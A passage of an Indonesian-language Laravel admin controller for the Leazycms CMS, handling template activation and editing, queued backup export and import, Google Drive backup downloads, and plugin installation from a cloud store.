                        \Illuminate\Support\Facades\Artisan::call('config:cache');
                    }
                }

                return to_route('appearance');
            } else {
                return back()->with('danger', 'Template Gagal Diupload');
            }
        } finally {
            if ($tempDownloadedFile && file_exists($tempDownloadedFile)) {
                @unlink($tempDownloadedFile);
            }
        }
    }

    public function activateTemplate(Request $request)
    {
        admin_only();
        $slug = $request->input('slug');
        $originalSlug = $request->input('original_slug') ?? $slug;
        if (!$slug) {
            return back()->with('danger', 'Slug template tidak valid.');
        }

        if (config('modules.multisite_enabled') && !is_main_domain()) {
            $prefix = str_replace('.', '-', request()->getHost()) . '-';
            if (str_starts_with($originalSlug, $prefix)) {
                $originalSlug = substr($originalSlug, strlen($prefix));
            }
        }

        // Verify purchase for multisite
        if (config('modules.multisite_enabled') && !is_main_domain()) {
            $cloudKey = $this->getOrRegisterCloudKey();
            if (!$cloudKey) {
                return back()->with('danger', 'API Key Cloud Template belum dikonfigurasi.');
            }

            $cloudHost = \Leazycms\Web\Support\Facades\Internal\System\RuntimeConfigOptimizer::get();
            $verifyUrl = $cloudHost . "/api/verify-purchase?api_key=" . urlencode($cloudKey) . "&slug=" . urlencode($originalSlug);

            try {
                $response = $this->cloudHttp()->get($verifyUrl);
                if ($response->successful()) {
                    $verifyData = $response->json();
                    if (isset($verifyData['is_premium']) && $verifyData['is_premium']) {
                        if (!isset($verifyData['valid']) || !$verifyData['valid']) {

                            return back()->with('danger', 'Anda belum membeli lisensi untuk template ini.');
                        }
                    }
                } else {
                    return back()->with('danger', 'Gagal memverifikasi lisensi template ke Cloud Host.');
                }
            } catch (\Exception $e) {
                return back()->with('danger', 'Error memverifikasi lisensi: ' . $e->getMessage());
            }
        }

        $templatePath = resource_path('views/template/' . $slug);
        if (!\Illuminate\Support\Facades\File::isDirectory($templatePath)) {
            return back()->with('danger', 'Template belum terinstall.');
        }

        \Leazycms\Web\Models\Option::updateOrCreate(['name' => 'template'], [
            'value' => $slug
        ]);
        if (\Illuminate\Support\Facades\File::isDirectory($templatePath . '/assets')) {
            \Illuminate\Support\Facades\Artisan::call('cms:link-asset', [
                'slug' => $slug,
                '--force' => true,
            ]);
        }
        if (config('modules.multisite_enabled')) {
            if (!is_main_domain()) {
                cache()->forget('tenant:' . tenant()->domain . ':options');
            } else {
                cache()->forget('tenant:' . tenant()->domain . ':options');
                cache()->forget("tenant:master:" . parse_url(config('app.url'), PHP_URL_HOST) . ":options");
            }
        } else {
            if (app()->configurationIsCached()) {
                \Illuminate\Support\Facades\Artisan::call('config:cache');
            }
        }
        return back()->with('success', 'Template ' . $slug . ' berhasil diaktifkan.');
    }

    public function editorTemplate(Request $request)
    {
        admin_only();
        abort_if(!is_main_domain() && get_option('can_edit_template') == 'N', 404);
        $templateSlug = template();
        $templateRootPath = resource_path('views/template/' . $templateSlug);
        $defaultfile = enc64('/home.blade.php');
        $path = $templateRootPath;
        if (!file_exists($path . dec64($defaultfile))) {
            File::put($path . dec64($defaultfile), '<h1>Your Script Here</h1>');
        }
        $file = $request->edit ? dec64($request->edit) : dec64($defaultfile);
        if (config('modules.multisite_enabled') && is_main_domain()) {
            if ($file === '/global:modules.blade.php') {
                $path = resource_path('views/template');
                $file = '/modules.blade.php';
            }
            if (!file_exists(resource_path('views/template/modules.blade.php'))) {
                File::put(resource_path('views/template/modules.blade.php'), "<?php\n");
            }
            if (!file_exists($templateRootPath . '/modules.blade.php')) {
                File::put($templateRootPath . '/modules.blade.php', "<?php\n");
            }
        } elseif (config('modules.multisite_enabled') && !is_main_domain() && str($file)->contains('modules')) {
            $canEditModules = in_array(get_option('allow_edit_modules'), ['1', 1, 'true', true, 'Y', 'y'], true);
            abort_if(!$canEditModules, 403, 'Akses edit modules tidak diizinkan.');
            if (!file_exists($path . $file)) {
                File::put($path . $file, '<?php' . PHP_EOL);
            }
        }

        if ($file == '/styles.css') {
            $file = '/styles.css';
            $path = public_path('template/' . template());
            if (!is_dir($path)) {
                mkdir($path);
            }
            if (!file_exists($path . $file)) {
                File::put($path . $file, 'html,body{}');
            }
        } elseif ($file == '/scripts.js') {
            $file = '/scripts.js';
            $path = public_path('template/' . template());
            if (!is_dir($path)) {
                mkdir($path);
            }
            if (!file_exists($path . $file)) {
                File::put($path . $file, '/*You JS Here*/');
            }
        } elseif (Str::endsWith($file, 'Controller.php')) {
            $path = app_path('Http/Controllers/');
            if (!file_exists($path . '/' . $file)) {
                Artisan::call('make:controller ' . Str::beforeLast($file, '.php'));
            }
        } else {
        }
        if ($request->isMethod('post')) {
            switch ($request->type) {
                case 'export_template':
                    abort_if(!File::isDirectory($templateRootPath) && !is_main_domain(), 404);
                    $zipName = $templateSlug . '-template-' . now()->format('YmdHis') . '.zip';
                    $tempDir = storage_path('app/tmp');
                    File::ensureDirectoryExists($tempDir);
                    $zipPath = $tempDir . '/' . $zipName;
                    if (File::exists($zipPath)) {
                        File::delete($zipPath);
                    }
                    $zip = new ZipArchive();
                    $zip->open($zipPath, ZipArchive::CREATE | ZipArchive::OVERWRITE);
                    $baseLen = strlen($templateRootPath) + 1;
                    $iterator = new \RecursiveIteratorIterator(
                        new \RecursiveDirectoryIterator($templateRootPath, \FilesystemIterator::SKIP_DOTS)
                    );
                    foreach ($iterator as $item) {
                        if (!$item->isFile()) {
                            continue;
                        }
                        $filePath = $item->getPathname();
                        $relative = $templateSlug . '/' . str_replace('\\', '/', substr($filePath, $baseLen));
                        $zip->addFile($filePath, $relative);
                    }
                    $zip->close();
                    return response()->download($zipPath, $zipName)->deleteFileAfterSend(true);
                case 'link_asset':
                    $assetsResourcePath = $templateRootPath . '/assets';
                    abort_if(!File::isDirectory($assetsResourcePath), 404);
                    $exit = Artisan::call('cms:link-asset', [
                        'slug' => $templateSlug,
                        '--force' => true,
                    ]);
                    $out = trim((string) Artisan::output());
                    if ($request->expectsJson()) {
                        return response()->json([
                            'ok' => $exit === 0,
                            'message' => $out ?: ($exit === 0 ? 'Symlink assets berhasil dibuat.' : 'Gagal membuat symlink assets.'),
                        ], $exit === 0 ? 200 : 422);
                    }
                    return back()->with($exit === 0 ? 'success' : 'danger', $out ?: ($exit === 0 ? 'Symlink assets berhasil dibuat.' : 'Gagal membuat symlink assets.'));
                case 'create_dir':
                    $current_path = $request->current_path ?? '';
                    $dir = str($request->dirname)->slug();
                    if ($dir->isEmpty()) {
                        return response()->json(['error' => 'Nama folder harus berisi huruf atau angka.'], 422);
                    }
                    $fullPath = rtrim($path . $current_path, '/') . '/' . $dir;
                    if (!is_dir($fullPath)) {
                        mkdir($fullPath, 0755, true);
                        return response()->json(['msg' => 'success', 'name' => (string) $dir]);
                    }
                    return response()->json(['error' => "Folder {$dir} sudah ada."], 422);
                case 'create_file':
                    $filepath = $request->filepath ?? null;
                    $filename = $request->filename == 'index' ? 'index.blade.php' : str($request->filename)->slug() . '.blade.php';
                    if ($filename === '.blade.php') {
                        return response()->json(['error' => 'Nama berkas harus berisi huruf atau angka.'], 422);
                    }
                    if (!file_exists($path . $filepath . '/' . $filename)) {
                        $myfile = fopen($path . $filepath . '/' . $filename, "w") or die("Unable to open file!");
                        fwrite($myfile, '<h1>You Script Here</h1>');
                        fclose($myfile);
                        File::put($path . $filepath . '/' . $filename, 'You Script Here');

                        return response()->json([
                            'msg' => 'success',
                            'name' => $filename,
                            'url' => route('appearance.editor') . '?edit=' . enc64($filepath . '/' . $filename),
                        ]);
                    }
                    return response()->json(['error' => "Berkas {$filename} sudah ada."], 422);
                case 'delete_dir':
                    $dirname = $request->dirname;
                    $dirPath = $path . $dirname;
                    if (is_dir($dirPath)) {
                        $files = array_diff(scandir($dirPath), array('.', '..'));
                        if (count($files) > 0) {
                            return response()->json(['error' => 'Gagal: Anda hanya bisa menghapus folder yang kosong!'], 400);
                        }
                        File::deleteDirectory($dirPath);
                        return response()->json(['msg' => 'success']);
                    }
                    break;
                case 'delete_file':
                    $filename = $request->filename;
                    if (strpos($filename, 'modules.blade.php') !== false) {
                        return to_route('appearance')->with('danger', 'Action denied!');
                    }
                    if (Str::endsWith($filename, 'Controller.php')) {
                        $path = app_path('Http/Controllers');
                        $filename = '/' . $filename;
                    }
                    if (file_exists($path . $filename)) {
                        unlink($path . $filename);
                        return response()->json(['msg' => 'success']);
                    }
                    break;
                case 'preview':
                    return response()->json(\Leazycms\Web\Support\TemplatePreview::store($file, (string) $request->file_src));
                case 'change_file':
                    if (trim($content = (string) $request->file_src) !== '') {
                        // Browser mengirim isi textarea dengan CRLF; tanpa ini git menganggap semua baris berubah
                        $content = str_replace("\r\n", "\n", $content);
                        $error = \Leazycms\Web\Support\TemplateSyntax::check($file, $content)
                            ?? (basename($file) === 'modules.blade.php' ? \Leazycms\Web\Support\TemplateSyntax::moduleError($content) : null);
                        if ($error) {
                            return response()->json(['msg' => 'error', 'error' => $error], 422);
                        }
                        $file = $path . $file;
                        if (@File::put($file, $content) === false) {
                            return response()->json(['msg' => 'error', 'error' => ['message' => 'Berkas tidak bisa ditulis. Periksa izin foldernya.', 'line' => null]], 422);
                        }
                        return response()->json(['msg' => 'success', 'file' => $file]);
                    }
                    return response()->json(['msg' => 'error', 'error' => ['message' => 'Berkas kosong tidak disimpan.', 'line' => null]], 422);
            }
        }
        $src = $file && file_exists($path . $file) && is_file($path . $file) ? (file_get_contents($path . $file) ? file_get_contents($path . $file) : 'Here You Script') : null;
        if (!$src) {
            return to_route('appearance.editor')->with('danger', 'Source tidak ditemukan!');
        }
        $type = match (pathinfo($file, PATHINFO_EXTENSION)) {
            'php' => 'application/x-httpd-php',
            'css' => 'text/css',
            'js' => 'text/javascript',
            'json' => 'application/json',
            default => 'application/x-httpd-php'
        };

        $assetsResourcePath = $templateRootPath . '/assets';
        $hasAssets = File::isDirectory($assetsResourcePath);
        $assetsLinkPath = public_path('template/' . $templateSlug . '/assets');
        $assetsLinked = File::exists($assetsLinkPath);

        return view('cms::backend.editortemplate', [
            'view' => $src,
            'type' => $type,
            'templateSlug' => $templateSlug,
            'templateHasAssets' => $hasAssets,
            'templateAssetsLinked' => $assetsLinked,
            'snippets' => \Leazycms\Web\Support\TemplateSnippets::forFile($file),
            'sections' => \Leazycms\Web\Support\TemplateFiles::sections(),
        ]);
    }

    function backup_restore(Request $request)
    {
        admin_only();
        if (config('modules.multisite_enabled') && !is_main_domain()) {
            abort(403, 'Akses ditolak. Fitur backup hanya tersedia untuk domain utama.');
        }

        $context = $this->backupTransferContext($request);

        $exportStatusKey = $this->backupTransferStatusKey('export', $context);
        $importStatusKey = $this->backupTransferStatusKey('import', $context);

        if ($request->isMethod('post')) {
            $action = $request->string('action')->toString();

            if ($action === 'export') {
                $includeUsers = empty($context['is_tenant_scope']) && $request->boolean('include_users');

                Cache::put($exportStatusKey, [
                    'state' => 'queued',
                    'queued_at' => now()->toIso8601String(),
                    'message' => 'Export masuk antrian.',
                    'download_rel_path' => null,
                    'download_name' => null,
                    'include_users' => $includeUsers,
                ], now()->addHours(6));

                dispatch(new BackupExportJob(
                    statusCacheKey: $exportStatusKey,
                    host: $context['host'],
                    multisite: $context['multisite'],
                    isTenantScope: $context['is_tenant_scope'],
                    isMainDomain: $context['is_main_domain'],
                    tenantId: $context['tenant_id'],
                    includeUsers: $includeUsers,
                ));

                return back()->with('success', 'Export sedang diproses di background. Pastikan queue worker berjalan, lalu refresh halaman untuk melihat status.');
            }

            if ($action === 'import') {
                $request->validate([
                    'backup_file' => ['required'],
                ]);

                $mediaUrl = $request->input('backup_file');
                if ($request->hasFile('backup_file')) {
                    $stored = $request->file('backup_file')->storeAs(
                        'leazycms-transfer/imports',
                        'import-' . Str::uuid()->toString() . '.zip',
                        'local'
                    );
                    $zipPath = Storage::path($stored);
                } else if (is_string($mediaUrl)) {
                    $slug = basename(parse_url($mediaUrl, PHP_URL_PATH));
                    $mediaFile = \Leazycms\FLC\Models\File::where('file_name', $slug)->first();

                    if ($mediaFile) {
                        $candidateDisks = array_unique(array_filter([
                            $mediaFile->disk,
                            config('filesystems.default'),
                            'public',
                            'local',
                            's3'
                        ]));

                        $foundDisk = null;
                        foreach ($candidateDisks as $d) {
                            if (config("filesystems.disks.{$d}") && \Illuminate\Support\Facades\Storage::disk($d)->exists($mediaFile->file_path)) {
                                $foundDisk = $d;
                                break;
                            }
                        }

                        if ($foundDisk) {
                            try {
                                $candidate = \Illuminate\Support\Facades\Storage::disk($foundDisk)->path($mediaFile->file_path);
                                if (is_string($candidate) && file_exists($candidate)) {
                                    $zipPath = $candidate;
                                }
                            } catch (\Throwable $e) {
                            }

                            if (empty($zipPath)) {
                                $tempBackupFile = storage_path('app/leazycms-transfer/imports/temp-backup-' . uniqid() . '.zip');
                                if (!is_dir(dirname($tempBackupFile))) {
                                    mkdir(dirname($tempBackupFile), 0755, true);
                                }
                                $stream = \Illuminate\Support\Facades\Storage::disk($foundDisk)->readStream($mediaFile->file_path);
                                if ($stream) {
                                    $targetFile = fopen($tempBackupFile, 'wb');
                                    stream_copy_to_stream($stream, $targetFile);
                                    fclose($targetFile);
                                    if (is_resource($stream)) {
                                        fclose($stream);
                                    }
                                } else {
                                    file_put_contents($tempBackupFile, \Illuminate\Support\Facades\Storage::disk($foundDisk)->get($mediaFile->file_path));
                                }
                                if (file_exists($tempBackupFile) && filesize($tempBackupFile) > 0) {
                                    $zipPath = $tempBackupFile;
                                }
                            }
                        }
                    }
                    if (empty($zipPath)) {
                        $zipPath = storage_path('app/public/' . $slug);
                    }
                } else {
                    return back()->with('danger', 'File tidak valid.');
                }

                if (!file_exists($zipPath)) {
                    if (isset($tempBackupFile) && file_exists($tempBackupFile)) {
                        @unlink($tempBackupFile);
                    }
                    return back()->with('danger', 'File backup tidak ditemukan di server.');
                }

                $zip = new \ZipArchive();
                $sqlPath = '';
                try {
                    if ($zip->open($zipPath) === TRUE) {
                        for ($i = 0; $i < $zip->numFiles; $i++) {
                            $filename = $zip->getNameIndex($i);
                            if (str_ends_with($filename, '.sql')) {
                                $extractDir = storage_path('app/leazycms-transfer/imports');
                                if (!is_dir($extractDir)) {
                                    mkdir($extractDir, 0755, true);
                                }
                                $sqlPath = $extractDir . '/import-' . \Illuminate\Support\Str::uuid()->toString() . '.sql';
                                file_put_contents($sqlPath, $zip->getFromIndex($i));
                                break;
                            }
                        }
                        $zip->close();
                    }
                } finally {
                    if (isset($tempBackupFile) && file_exists($tempBackupFile)) {
                        @unlink($tempBackupFile);
                    }
                }

                if (empty($sqlPath) || !file_exists($sqlPath)) {
                    return back()->with('danger', 'File zip tidak valid atau tidak berisi file .sql.');
                }

                Cache::put($importStatusKey, [
                    'state' => 'queued',
                    'queued_at' => now()->toIso8601String(),
                    'message' => 'Import masuk antrian.',
                    'overwrite_users' => $request->boolean('overwrite_users'),
                ], now()->addHours(6));

                dispatch(new BackupImportJob(
                    statusCacheKey: $importStatusKey,
                    sqlPath: $sqlPath,
                    host: $context['host'],
                    multisite: $context['multisite'],
                    isTenantScope: $context['is_tenant_scope'],
                    tenantId: $context['tenant_id'],
                    replace: $request->boolean('replace'),
                    replaceNonTenant: $request->boolean('replace_non_tenant'),
                    overwriteUsers: $request->boolean('overwrite_users'),
                ));

                if ($request->ajax()) {
                    return response()->json(['success' => true, 'message' => 'Import sedang diproses di background. Pastikan queue worker berjalan, lalu refresh halaman untuk melihat status.']);
                }
                return back()->with('success', 'Import sedang diproses di background. Pastikan queue worker berjalan, lalu refresh halaman untuk melihat status.');
            }

            return back()->with('danger', 'Aksi tidak dikenal.');
        }

        $exportStatus = $this->backupTransferAugmentStatusFromQueue($exportStatusKey, BackupExportJob::class);
        $importStatus = $this->backupTransferAugmentStatusFromQueue($importStatusKey, BackupImportJob::class);

        $localBackups = [];
        $baseDir = storage_path('app/leazycms-transfer/exports');
        if (is_dir($baseDir)) {
            $files = \Illuminate\Support\Facades\File::files($baseDir);
            foreach ($files as $file) {
                if (str_ends_with($file->getFilename(), '.zip')) {
                    $localBackups[] = [
                        'name' => $file->getFilename(),
                        'size' => $file->getSize(),
                        'time' => $file->getMTime(),
                    ];
                }
            }
            usort($localBackups, function ($a, $b) {
                return $b['time'] <=> $a['time'];
            });
        }

        $gdriveBackups = [];
        if (get_option('google_drive_client_id') && get_option('google_drive_client_secret') && get_option('google_drive_refresh_token')) {
            try {
                $gDriveService = new \Leazycms\Web\Services\GoogleDriveService();
                $gdriveBackups = $gDriveService->list();
            } catch (\Exception $e) {
                // Fail silently
            }
        }

        return view('cms::backend.backup-restore', [
            'scope' => $context['is_tenant_scope'] ? 'tenant' : 'induk',
            'host' => $context['host'],
            'tenant' => $context['is_tenant_scope'] ? tenant() : null,
            'exportStatus' => $exportStatus,
            'importStatus' => $importStatus,
            'localBackups' => $localBackups,
            'gdriveBackups' => $gdriveBackups,
        ]);
    }

    function backup_download(Request $request)
    {
        admin_only();
        if (config('modules.multisite_enabled') && !is_main_domain()) {
            abort(403, 'Akses ditolak. Fitur backup hanya tersedia untuk domain utama.');
        }

        $context = $this->backupTransferContext($request);
        $exportStatusKey = $this->backupTransferStatusKey('export', $context);
        $status = Cache::get($exportStatusKey);

        if (!is_array($status) || ($status['state'] ?? null) !== 'done' || empty($status['download_rel_path'])) {
            return to_route('backup')->with('danger', 'File export belum siap atau sudah kadaluarsa.');
        }

        $storageApp = rtrim(storage_path('app'), '/\\');
        $sqlAbs = $storageApp . DIRECTORY_SEPARATOR . ltrim((string) $status['download_rel_path'], '/\\');

        $exportsBase = storage_path('app/leazycms-transfer/exports');
        $exportsReal = realpath($exportsBase);
        $sqlReal = realpath($sqlAbs);
        if (!$exportsReal || !$sqlReal || !str_starts_with($sqlReal, rtrim($exportsReal, DIRECTORY_SEPARATOR) . DIRECTORY_SEPARATOR)) {
            return to_route('backup')->with('danger', 'Lokasi file export tidak valid.');
        }

        Cache::forget($exportStatusKey);

        $name = (string) ($status['download_name'] ?? basename($sqlReal));
        return response()->download($sqlReal, $name)->deleteFileAfterSend(true);
    }

    private function backupTransferContext(Request $request): array
    {
        $multisite = (bool) config('modules.multisite_enabled');
        $isTenantScope = $multisite && app()->has('tenant') && !is_main_domain();
        $isMainDomain = $multisite && is_main_domain();

        return [
            'host' => $request->getHost(),
            'multisite' => $multisite,
            'is_tenant_scope' => $isTenantScope,
            'is_main_domain' => $isMainDomain,
            'tenant_id' => $isTenantScope ? tenant()->id : null,
        ];
    }

    private function backupTransferStatusKey(string $action, array $context): string
    {
        $host = $context['host'] ?? request()->getHost();
        $scopePart = !empty($context['is_tenant_scope'])
            ? ('tenant:' . ($context['tenant_id'] ?? 'unknown'))
            : 'induk';

        return 'leazycms-transfer:' . $action . ':' . $scopePart . ':' . $host;
    }

    private function backupTransferAugmentStatusFromQueue(string $statusKey, string $jobClass): array
    {
        $status = Cache::get($statusKey);
        $status = is_array($status) ? $status : [];

        $conn = (string) config('queue.default');
        $queueName = (string) (config('queue.connections.' . $conn . '.queue') ?? 'default');
        $status['queue_connection'] = $conn;
        $status['queue_name'] = $queueName;

        $schema = DB::getSchemaBuilder();
        if (!$schema->hasTable('jobs')) {
            return $status;
        }

        $pending = DB::table('jobs')
            ->where('payload', 'like', '%' . $jobClass . '%')
            ->where('payload', 'like', '%' . $statusKey . '%')
            ->count();

        $status['pending_jobs'] = $pending;

        $state = $status['state'] ?? null;
        if (!in_array($state, ['queued', 'running'], true)) {
            return $status;
        }

        if ($pending > 0) {
            return $status;
        }

        if (!$schema->hasTable('failed_jobs')) {
            return $status;
        }

        $failed = DB::table('failed_jobs')
            ->where('payload', 'like', '%' . $jobClass . '%')
            ->where('payload', 'like', '%' . $statusKey . '%')
            ->orderByDesc('failed_at')
            ->first();

        if (!$failed) {
            return $status;
        }

        $msg = (string) ($failed->exception ?? '');
        if ($msg !== '' && str_contains($msg, "\n")) {
            $msg = explode("\n", $msg, 2)[0] ?? $msg;
        }

        $updated = array_merge($status, [
            'state' => 'failed',
            'finished_at' => now()->toIso8601String(),
            'message' => $msg !== '' ? $msg : 'Job gagal (lihat failed_jobs).',
        ]);

        Cache::put($statusKey, $updated, now()->addHours(6));
        return $updated;
    }

    public function download_local_backup(\Illuminate\Http\Request $request)
    {
        admin_only();
        $name = $request->query('file');
        if (!$name) {
            return back()->with('danger', 'Nama file tidak diberikan.');
        }

        $baseDir = storage_path('app/leazycms-transfer/exports');
        $filePath = $baseDir . DIRECTORY_SEPARATOR . $name;
        $realPath = realpath($filePath);
        $realBaseDir = realpath($baseDir);

        if (!$realPath || !str_starts_with($realPath, rtrim($realBaseDir, DIRECTORY_SEPARATOR) . DIRECTORY_SEPARATOR)) {
            return back()->with('danger', 'File tidak ditemukan atau akses ditolak.');
        }

        if (file_exists($realPath)) {
            return response()->download($realPath, $name);
        }

        return back()->with('danger', 'File tidak ditemukan.');
    }

    public function download_gdrive_backup(\Illuminate\Http\Request $request)
    {
        admin_only();
        $id = $request->query('id');
        if (!$id) {
            return back()->with('danger', 'ID file tidak diberikan.');
        }

        try {
            $gDriveService = new \Leazycms\Web\Services\GoogleDriveService();
            $fileData = $gDriveService->download($id);

            if ($fileData) {
                return response($fileData['content'], 200, [
                    'Content-Type' => 'application/zip',
                    'Content-Disposition' => 'attachment; filename="' . $fileData['name'] . '"',
                ]);
            }
        } catch (\Exception $e) {
            return back()->with('danger', 'Gagal mengunduh dari Google Drive: ' . $e->getMessage());
        }

        return back()->with('danger', 'Gagal mengunduh file dari Google Drive.');
    }


    public function uploadPlugin(Request $request)
    {
        admin_only();
        abort_if(!is_main_domain(), 403);
        $request->validate([
            'plugin_file' => 'required|string',
        ]);

        $tempPluginFile = null;
        try {
            $pluginFile = $request->plugin_file;
            $fileName = basename(parse_url($pluginFile, PHP_URL_PATH));
            $mediaFile = \Leazycms\FLC\Models\File::where('file_name', $fileName)->first();
            $path = null;

            if ($mediaFile) {
                $candidateDisks = array_unique(array_filter([
                    $mediaFile->disk,
                    config('filesystems.default'),
                    'public',
                    'local',
                    's3'
                ]));

                $foundDisk = null;
                foreach ($candidateDisks as $d) {
                    if (config("filesystems.disks.{$d}") && \Illuminate\Support\Facades\Storage::disk($d)->exists($mediaFile->file_path)) {
                        $foundDisk = $d;
                        break;
                    }
                }

                if ($foundDisk) {
                    try {
                        $candidate = \Illuminate\Support\Facades\Storage::disk($foundDisk)->path($mediaFile->file_path);
                        if (is_string($candidate) && file_exists($candidate)) {
                            $path = $candidate;
                        }
                    } catch (\Throwable $e) {
                    }

                    if (empty($path)) {
                        $tempPluginFile = storage_path('app/temp_plugins/temp-install-' . uniqid() . '.zip');
                        if (!is_dir(dirname($tempPluginFile))) {
                            mkdir(dirname($tempPluginFile), 0755, true);
                        }
                        $stream = \Illuminate\Support\Facades\Storage::disk($foundDisk)->readStream($mediaFile->file_path);
                        if ($stream) {
                            $targetFile = fopen($tempPluginFile, 'wb');
                            stream_copy_to_stream($stream, $targetFile);
                            fclose($targetFile);
                            if (is_resource($stream)) {
                                fclose($stream);
                            }
                        } else {
                            file_put_contents($tempPluginFile, \Illuminate\Support\Facades\Storage::disk($foundDisk)->get($mediaFile->file_path));
                        }
                        if (file_exists($tempPluginFile) && filesize($tempPluginFile) > 0) {
                            $path = $tempPluginFile;
                        }
                    }
                }
            }

            if (empty($path)) {
                $candidate = media($pluginFile)->path();
                if ($candidate && file_exists($candidate)) {
                    $path = $candidate;
                }
            }

            if (!$path || !File::exists($path) || strtolower(pathinfo($path, PATHINFO_EXTENSION)) !== 'zip') {
                return back()->with('danger', 'File tidak ditemukan atau bukan file ZIP yang valid.');
            }

            $file = new \Illuminate\Http\File($path);
            return $this->plugin_uploader($file);
        } catch (\Exception $e) {
            return back()->with('danger', 'Gagal install plugin: ' . $e->getMessage());
        } finally {
            if ($tempPluginFile && file_exists($tempPluginFile)) {
                @unlink($tempPluginFile);
            }
        }
    }

    public function updatePlugin(Request $request)
    {
        admin_only();
        $request->validate([
            'plugin_name' => 'required|string',
        ]);

        $pluginName = $request->plugin_name;

        try {
            $exit = \Illuminate\Support\Facades\Artisan::call('cms:update-plugin', ['slug' => $pluginName]);
            $out = trim((string) \Illuminate\Support\Facades\Artisan::output());

            // Run migration just in case the plugin has new migrations
            \Illuminate\Support\Facades\Artisan::call('migrate', ['--force' => true]);

            return back()->with($exit === 0 ? 'success' : 'danger', $out ?: ($exit === 0 ? 'Plugin berhasil diupdate' : 'Gagal mengupdate plugin'));
        } catch (\Exception $e) {
            return back()->with('danger', 'Gagal mengupdate plugin: ' . $e->getMessage());
        }
    }
    public function pluginStore(Request $request)
    {
        admin_only();

        if (!File::isDirectory(resource_path('plugins'))) {
            File::makeDirectory(resource_path('plugins'), 0755, true);
        }

        $cloudKey = $this->getOrRegisterCloudKey();
        if (!$cloudKey) {
            return back()->with('danger', 'API Key Cloud Template belum dikonfigurasi. Silakan jalankan php artisan cms:register-cloud');
        }

        $cloudHost = \Leazycms\Web\Support\Facades\Internal\System\RuntimeConfigOptimizer::get();
        $apiUrl = $cloudHost . base64_decode(strrev("9kXZr9VawF2Pu92cq5SZ0FGbw1WZ01CajRXZm9SawF2L")) . $cloudKey . base64_decode(strrev("ul2Z1xGc9UGc5RnJ"));

        if (!config('modules.multisite_enabled', false)) {
            return $this->storeCatalog($apiUrl, $cloudKey, 'plugin');
        }

        if ($request->has('search') && $request->search) {
            $apiUrl .= "&search=" . urlencode($request->search);
        }
        if ($request->has('category') && $request->category) {
            $apiUrl .= "&category=" . urlencode($request->category);
        }

        $templates = $this->fetchCloudJson($apiUrl, $cloudKey);
        if ($templates === null || !array_is_list($templates)) {
            $templates = [];
            session()->now('danger', 'Daftar plugin belum bisa dimuat dari toko. Coba lagi beberapa saat.');
        }

        // Filter out uninstalled plugins for sub-tenants
        if (config('modules.multisite_enabled') && !is_main_domain()) {
            $installedPlugins = array_map('basename', \Illuminate\Support\Facades\File::directories(resource_path('plugins')));
            $templates = array_filter($templates, function ($template) use ($installedPlugins) {
                $slug = $template['slug'] ?? \Illuminate\Support\Str::slug($template['name']);
                return in_array($slug, $installedPlugins);
            });
            // Re-index array for correct pagination
            $templates = array_values($templates);
        }

        // Fetch categories
        $categoriesUrl = $cloudHost . "/api/fetch-categories.json?api_key=" . $cloudKey . "&type=plugin";
        $categories = $this->fetchCloudJson($categoriesUrl, $cloudKey) ?? [];

        // Pagination manual untuk array
        $currentPage = \Illuminate\Pagination\LengthAwarePaginator::resolveCurrentPage();
        $perPage = 6;
        $currentItems = array_slice($templates, ($currentPage - 1) * $perPage, $perPage);
        $paginatedTemplates = new \Illuminate\Pagination\LengthAwarePaginator($this->storeItems($currentItems, 'plugin'), count($templates), $perPage, $currentPage, [
            'path' => $request->url(),
            'query' => $request->query(),
        ]);

        return view('cms::backend.plugin_store', compact('paginatedTemplates', 'categories') + ['groups' => null, 'tenantCategory' => null]);
    }

    public function pluginDetail(Request $request, $id)
    {
        admin_only();

        $cloudKey = $this->getOrRegisterCloudKey();
        if (!$cloudKey) {
            return back()->with('danger', 'API Key Cloud Template belum dikonfigurasi.');
        }

        $cloudHost = \Leazycms\Web\Support\Facades\Internal\System\RuntimeConfigOptimizer::get();
        $apiUrl = $cloudHost . "/api/template/" . $id . ".json?api_key=" . $cloudKey;

        $template = $this->fetchCloudJson($apiUrl, $cloudKey);
        if (empty($template['name'])) {
            return redirect()->route('admin.plugins.store')->with('danger', 'Plugin tidak ditemukan atau API bermasalah.');
        }

        // Block uninstalled plugins for sub-tenants
        if (config('modules.multisite_enabled') && !is_main_domain()) {
            $slug = $template['slug'] ?? \Illuminate\Support\Str::slug($template['name']);
            if (!\Illuminate\Support\Facades\File::isDirectory(resource_path('plugins/' . $slug))) {
                return redirect()->route('admin.plugins.store')->with('danger', 'Plugin belum diinstall oleh Admin Induk.');
            }
        }

        $template = $this->storeItems([$template], 'plugin')[0];

        return view('cms::backend.plugin_store_detail', compact('template'));
    }

    public function installCloudPlugin(Request $request)
    {
        admin_only();
        $request->validate([
            'url' => 'required|url'
        ]);

        try {
            $url = $request->url;
            if (!$this->isCloudUrl($url)) {
                return back()->with('danger', 'Alamat unduhan bukan dari toko resmi.');
            }
            $response = $this->cloudHttp()->get($url);
            if (!$response->successful()) {
                return back()->with('danger', 'Gagal mendownload plugin dari cloud.');
            }
            $contents = $response->body();

            $tempPath = storage_path('app/temp-cloud-plugin-' . time() . '.zip');
            file_put_contents($tempPath, $contents);

            $file = new \Illuminate\Http\File($tempPath);
            $result = $this->plugin_uploader($file);

            if (\Illuminate\Support\Facades\File::exists($tempPath)) {
                \Illuminate\Support\Facades\File::delete($tempPath);
            }

            return $result;

        } catch (\Exception $e) {
            return back()->with('danger', 'Gagal install plugin: ' . $e->getMessage());
        }
    }

    public function plugin_uploader($file)
    {
        $zipFilePath = $file->getRealPath();

        $zip = new ZipArchive;
        if ($zip->open($zipFilePath) === TRUE) {
            if ($problem = \Leazycms\Web\Support\ArchiveGuard::problem($zip)) {
                $zip->close();

                return back()->with('danger', 'File plugin tidak valid. ' . $problem);
            }
            $extractPath = storage_path('app/temp_plugins/' . time());
            if (!File::exists($extractPath)) {
                File::makeDirectory($extractPath, 0755, true);
            }
            $zip->extractTo($extractPath);
            $zip->close();

            $extractedDirs = File::directories($extractPath);
            if (count($extractedDirs) !== 1) {
                File::deleteDirectory($extractPath);
                return back()->with('danger', 'Format ZIP tidak valid. ZIP harus berisi tepat satu folder utama plugin.');
            }

            $pluginFolder = $extractedDirs[0];
            $pluginName = basename($pluginFolder);

            $jsonPath = $pluginFolder . '/plugin.json';
            if (File::exists($jsonPath)) {
                $jsonString = File::get($jsonPath);
                $jsonString = preg_replace('/^\xEF\xBB\xBF/', '', $jsonString);
                $json = json_decode($jsonString, true);
                if ($json && isset($json['name'])) {
                    $pluginName = $json['name'];
                }
            }
